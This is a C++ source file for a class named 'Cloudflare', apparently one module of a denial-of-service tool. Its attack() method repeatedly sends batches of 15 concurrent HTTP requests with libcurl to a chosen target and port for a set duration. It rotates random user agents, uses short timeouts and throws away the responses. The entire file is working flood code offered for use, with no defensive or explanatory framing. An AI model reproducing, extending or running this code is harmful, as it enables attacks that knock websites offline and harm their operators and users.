#include "Cloudflare.h"
#include "UserAgents.h"
#include <iostream>
#include <chrono>
#include <random>
#include <vector>
#include <curl/curl.h>

Cloudflare::Cloudflare(const std::string& target, int port, int duration) : target(target), port(port), duration(duration) {
}

size_t WriteCallback(void* contents, size_t size, size_t nmemb, void* userp) {
    return size * nmemb; // Return the number of bytes handled
}

void Cloudflare::attack() {
    CURLM* multi_handle;
    int still_running; // For checking whether the transfers are still running
    std::vector<CURL*> easy_handles;

    auto start_time = std::chrono::steady_clock::now();

    // Initialize CURL globally
    curl_global_init(CURL_GLOBAL_DEFAULT);

    // Create a multi handle
    multi_handle = curl_multi_init();

    // Continue requests for the given duration
    while (std::chrono::duration_cast<std::chrono::seconds>(std::chrono::steady_clock::now() - start_time).count() < duration) {
        std::string randomUserAgent = GetUserAgent();
        for (int i = 0; i < 15; i++) {
            CURL* curl = curl_easy_init();
            if (curl) {
                curl_easy_setopt(curl, CURLOPT_URL, target.c_str());
                curl_easy_setopt(curl, CURLOPT_USERAGENT, randomUserAgent.c_str());
                curl_easy_setopt(curl, CURLOPT_PORT, port);
                curl_easy_setopt(curl, CURLOPT_FOLLOWLOCATION, 0L);
                curl_easy_setopt(curl, CURLOPT_TIMEOUT, 2L);
                curl_easy_setopt(curl, CURLOPT_VERBOSE, 0L);
                curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, WriteCallback);
                curl_easy_setopt(curl, CURLOPT_WRITEDATA, NULL);

                curl_multi_add_handle(multi_handle, curl);
                easy_handles.push_back(curl);
            }
        }

        curl_multi_perform(multi_handle, &still_running);

        while (still_running) {
            CURLMcode mc;
            int numfds;
            mc = curl_multi_wait(multi_handle, NULL, 0, 1000, &numfds);
            if (mc != CURLM_OK) {
                std::cerr << "curl_multi_wait() failed, code " << mc << std::endl;
                break;
            }

            curl_multi_perform(multi_handle, &still_running);
        }

        for (CURL* easy_handle : easy_handles) {
            curl_multi_remove_handle(multi_handle, easy_handle);
            curl_easy_cleanup(easy_handle);
        }
        easy_handles.clear();
    }

    curl_multi_cleanup(multi_handle);

    curl_global_cleanup();
}
